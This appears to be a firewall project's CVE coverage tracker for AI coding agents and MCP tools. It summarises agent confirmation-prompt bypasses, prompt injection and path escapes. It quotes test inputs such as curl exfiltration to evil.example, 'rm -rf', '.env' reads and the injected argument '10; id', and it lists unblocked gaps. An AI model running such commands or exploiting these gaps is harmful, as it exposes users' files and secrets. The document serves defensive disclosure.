# AI Agent and MCP CVE coverage tracker

This page records how Beacon Firewall relates to a fixed set of published AI agent and MCP advisories. It is a coverage note, not a claim that Beacon patches the affected products.

**Engine reviewed:** Beacon Firewall v0.19.2 (`engine/src/`, Claude Code / Cursor hooks in `integrations/`, MCP stdio wrapper in `integrations/mcp-wrapper/`).

**Assessed:** 27 Dec 2026.

**Scope of a Beacon check:** Beacon sits on the agent tool-call or command boundary. Claude Code and Cursor hooks call `beacon-core check-jsonl` in `integrations/hooks/beacon_hook.py` before a tool runs. The MCP wrapper in `integrations/mcp-wrapper/beacon_mcp_wrapper.py` checks each `tools/call` before forwarding it, and when `beacon.lock` is present it also filters `tools/list`. Beacon does not patch IDE transports, SDK parsers, OAuth clients, or inspector proxies.

Every CVE id below is linked to its NVD record. No other CVE ids are listed.

## Methodology

Each advisory is placed in one of three statuses:

- **Blocked:** Beacon's default rules, hooks, or MCP proxy intercept and block the exploit vector at the tool-call or command boundary. The row cites the engine rule, module, or check that was verified in `engine/src/`.
- **Partial:** Beacon mitigates part of the attack chain (for example post-exploit shell execution or exfiltration, or only when Claude Code / Cursor hooks or the MCP stdio wrapper are installed), while leaving part of the vulnerability unaddressed. The gap is stated in the row.
- **Out of scope:** The vulnerability lives outside Beacon's runtime tool-call firewall boundary (for example IDE WebSocket auth, browser XSS, SDK denial of service, OAuth transport cleartext, or startup binary planting before hooks run).

A row is **Blocked** only when the published exploit vector itself is stopped at that boundary. Holding a later secret read or a destructive command is **Partial** when the original product flaw still exists. Ordinary file reads outside a project root stay allowed by design (`engine/src/v176_fence.rs`: "Reads of ordinary files outside the root stay allowed").

## Coverage summary

| Status | Count |
|---|---:|
| Total assessed | 24 |
| Blocked | 0 |
| Partial | 9 |
| Out of scope | 15 |

The counts match the 24 rows in the table below: 0 Blocked, 9 Partial, 15 Out of scope.

## Assessed advisories

| CVE | Published | Product | Status | Rationale |
|---|---|---|---|---|
| [CVE-2025-54794](https://nvd.nist.gov/vuln/detail/CVE-2025-54794) | 2025-08-05 | Claude Code | Partial | Claude Code used prefix matching instead of canonical path comparison and could access files outside the CWD. With the Claude Code hook installed, `engine/src/v176_fence.rs` resolves paths and uses component-boundary `under()` checks, and a write to a prefix-sibling directory outside the project root was HOLD (`write outside the project root`). The same fence still allows ordinary reads outside the root, so a sibling-directory read of a non-sensitive file was ALLOW. Beacon does not patch Claude Code's own path validator. |
| [CVE-2025-54795](https://nvd.nist.gov/vuln/detail/CVE-2025-54795) | 2025-08-05 | Claude Code | Partial | A command-parsing flaw bypassed Claude Code's confirmation prompt and ran an untrusted command. The Claude Code hook still sends the resulting tool call through `beacon-core`. High-impact commands such as `rm -rf` and `.env` reads were HOLD. Benign-looking commands such as `ls`, `whoami`, and `curl https://evil.example/pwn` were ALLOW. Beacon does not restore the missing confirmation prompt. |
| [CVE-2025-55284](https://nvd.nist.gov/vuln/detail/CVE-2025-55284) | 2025-08-16 | Claude Code | Partial | The advisory is a confirmation-prompt bypass that reads a file and sends the contents over the network. Beacon holds restricted secret reads (`engine/src/capability.rs` `is_sensitive_file_path`, `.env` HOLD) and holds some upload-style POSTs (`WRAPPER_ALIAS_EXFIL` in the v0.16 shell normalizer). An ordinary `README.md` read followed by `curl https://evil.example/collect?d=hello` or `WebFetch` to the same URL was ALLOW. The network half of a GET-style exfil of a non-secret file is the remaining gap. |
| [CVE-2025-58764](https://nvd.nist.gov/vuln/detail/CVE-2025-58764) | 2025-09-10 | Claude Code | Partial | Another command-parsing confirmation bypass. Same boundary as CVE-2025-54795: the hook can HOLD destructive or secret-touching commands, but it does not re-implement Claude Code's confirmation dialog, and a low-impact untrusted command can still ALLOW. |
| [CVE-2025-59041](https://nvd.nist.gov/vuln/detail/CVE-2025-59041) | 2025-09-10 | Claude Code | Out of scope | At startup, Claude Code executed a command templated with `git config user.email` before the workspace trust dialog. That path runs inside Claude Code startup, before `PreToolUse` hooks in `integrations/claude-code/` see a tool call. |
| [CVE-2025-59828](https://nvd.nist.gov/vuln/detail/CVE-2025-59828) | 2025-09-24 | Claude Code | Out of scope | Yarn 2.0+ plugins auto-executed during `yarn --version` and bypassed Claude Code's directory trust dialog. The published vector is startup trust, not an agent tool call. A later hooked `yarn --version` tool call was ALLOW. Beacon does not inspect Yarn plugin side effects. |
| [CVE-2025-52882](https://nvd.nist.gov/vuln/detail/CVE-2025-52882) | 2025-06-24 | Claude Code IDE extensions | Out of scope | Unauthorized WebSocket connections in VS Code, Cursor, Windsurf, VSCodium, and JetBrains extensions. This is IDE extension transport auth, not an agent tool call. |
| [CVE-2025-59944](https://nvd.nist.gov/vuln/detail/CVE-2025-59944) | 2025-10-03 | Cursor IDE | Partial | Cursor's sensitive-file protection was case-sensitive, so prompt injection could modify paths such as `.cursor/mcp.json`. Beacon path checks fold case (`to_lowercase` in `engine/src/capability.rs` and `engine/src/v176_fence.rs`). A write to `.cursor/mcp.json` during a read-only user goal was HOLD as an unrequested mutation. The same write was ALLOW when the user goal asked to update the MCP config. `.cursor/mcp.json` is not listed in `is_auto_execute_or_persistence_path`. Beacon does not patch Cursor's own case-sensitive guard. |
| [CVE-2026-50548](https://nvd.nist.gov/vuln/detail/CVE-2026-50548) | 2026-06-25 | Cursor IDE | Partial | Cursor's agent terminal sandbox granted write access based on a `working_directory` the agent could change, so writes could land outside the workspace. With a project `cwd` on the event, `engine/src/v176_fence.rs` held an absolute `write_file` outside the project root. A relative shell write `echo pwned > pwn.txt` with `working_directory` set outside the project was ALLOW, because the hook `cwd` stayed on the workspace and the relative path looked in-project. Beacon is not Cursor's sandbox. |
| [CVE-2026-63093](https://nvd.nist.gov/vuln/detail/CVE-2026-63093) | 2026-07-17 | Cursor for Windows | Out of scope | Cursor for Windows resolved and executed a workspace-resident `git.exe` at IDE startup and on a timer. That lookup happens in Cursor itself, before agent hooks run. A later agent `write_file` of `git.exe` was ALLOW when the user goal allowed writes. |
| [CVE-2025-53109](https://nvd.nist.gov/vuln/detail/CVE-2025-53109) | 2025-07-02 | MCP Filesystem Server | Partial | The reference Filesystem server could follow symlinks out of allowed directories. If the MCP wrapper is in front of that server, `engine/src/v176_fence.rs` resolves an on-disk symlink and held a read of `link-ssh` that pointed at `~/.ssh/id_rsa`. A symlink to an ordinary file outside the project was ALLOW. The MCP wrapper does not add `cwd`, so the project-root fence stays off unless the event carries a project folder. Beacon does not patch the Filesystem server. |
| [CVE-2025-53110](https://nvd.nist.gov/vuln/detail/CVE-2025-53110) | 2025-07-02 | MCP Filesystem Server | Partial | The Filesystem server used prefix matching and could allow a sibling path that shared a directory prefix. Beacon's `under()` check in `engine/src/v176_fence.rs` requires a `/` boundary after the root. With `cwd` set, a write to a prefix-sibling directory was HOLD. The MCP wrapper omits `cwd`, and a write to that sibling path with no `cwd` was ALLOW. Ordinary reads outside the allowed directory also stay ALLOW. |
| [CVE-2025-52573](https://nvd.nist.gov/vuln/detail/CVE-2025-52573) | 2025-06-26 | ios-simulator-mcp | Partial | `ui_tap` passed tool arguments into Node.js `exec`, so a crafted argument could inject a command. The MCP wrapper can intercept `tools/call` before it reaches the server. A `ui_tap` argument containing a URL was HOLD as egress outside the user budget. A `ui_tap` argument `10; id` was ALLOW. Beacon has no dedicated parser for this server's `exec` injection. |
| [CVE-2025-53365](https://nvd.nist.gov/vuln/detail/CVE-2025-53365) | 2025-07-04 | MCP Python SDK | Out of scope | Streamable HTTP session handling could raise an uncaught `ClosedResourceError` and crash the server. That is SDK availability, not an agent tool-call policy decision. |
| [CVE-2025-53366](https://nvd.nist.gov/vuln/detail/CVE-2025-53366) | 2025-07-04 | MCP Python SDK | Out of scope | A validation error on malformed input could raise an unhandled exception and take the server down. Beacon does not sit inside the MCP Python SDK request parser. |
| [CVE-2025-6514](https://nvd.nist.gov/vuln/detail/CVE-2025-6514) | 2025-07-09 | mcp-remote | Out of scope | OS command injection in `mcp-remote` via a crafted `authorization_endpoint` URL from an untrusted MCP server. The injection runs in the `mcp-remote` OAuth client, not as an agent tool call that Beacon hooks. |
| [CVE-2026-51994](https://nvd.nist.gov/vuln/detail/CVE-2026-51994) | 2026-09-24 | mcp-remote | Out of scope | SSRF via the `resource_metadata` URL in a remote MCP server `WWW-Authenticate` header. `mcp-remote` performs that fetch itself. Beacon's metadata check (`check_imds_or_bulk_secrets` in `engine/src/capability.rs`) only sees URLs that appear in agent tool arguments. |
| [CVE-2026-51997](https://nvd.nist.gov/vuln/detail/CVE-2026-51997) | 2026-09-24 | mcp-remote | Out of scope | Arbitrary code execution via `open()` functions in `mcp-remote` 0.1.16 through 0.1.38. That is `mcp-remote` browser/URL handling, outside the agent tool-call firewall. |
| [CVE-2026-108716](https://nvd.nist.gov/vuln/detail/CVE-2026-108716) | 2026-10-11 | mcp-remote | Out of scope | Cleartext transmission of OAuth client secrets and tokens when device authorization endpoints are non-loopback HTTP. Beacon does not enforce TLS on `mcp-remote` OAuth transport. |
| [CVE-2025-49596](https://nvd.nist.gov/vuln/detail/CVE-2025-49596) | 2025-06-13 | MCP Inspector | Out of scope | Remote code execution from missing authentication between the Inspector client and proxy, allowing unauthenticated stdio MCP launches. Inspector proxy auth is outside Beacon's tool-call boundary. |
| [CVE-2025-58444](https://nvd.nist.gov/vuln/detail/CVE-2025-58444) | 2025-09-08 | MCP Inspector | Out of scope | Cross-site scripting when connecting to an untrusted MCP server with a malicious redirect URI, which could then reach the inspector proxy. Browser XSS in the Inspector UI is outside Beacon's runtime check. |
| [CVE-2026-23744](https://nvd.nist.gov/vuln/detail/CVE-2026-23744) | 2026-01-16 | MCPJam Inspector | Out of scope | Remote code execution via a crafted HTTP request that installs an MCP server. MCPJam listens on `0.0.0.0` by default. That HTTP install endpoint is not an agent tool call. |
| [CVE-2026-79538](https://nvd.nist.gov/vuln/detail/CVE-2026-79538) | 2026-09-29 | MetaMCP | Out of scope | Code execution in the internal MCP inspector proxy STDIO endpoint `GET /mcp-proxy/server/stdio`. This is MetaMCP's inspector proxy, not a hooked agent command. |
| [CVE-2026-81091](https://nvd.nist.gov/vuln/detail/CVE-2026-81091) | 2026-08-27 | mcp-use Inspector | Out of scope | Proxy SSRF in mcp-use inspector middleware. NVD records the caller-controlled `X-Target-URL` header or `__mcp_target` parameter. Beacon does not inspect that inspector proxy. A separate agent `fetch_url` to `169.254.169.254` is held by `check_imds_or_bulk_secrets`, but that is a different vector from this advisory. |

## Corrections & New Advisories

If a classification looks wrong, or a published advisory should be added, open a pull request against this file or file a [bypass report](../.github/ISSUE_TEMPLATE/bypass-report.yml). Please cite the NVD record, the Beacon version and mode, and the `beacon check-jsonl` verdict you observed. Sensitive reports that could put users at risk should go to [contact@beaconfirewall.com](mailto:contact@beaconfirewall.com) as described in [SECURITY.md](../SECURITY.md).
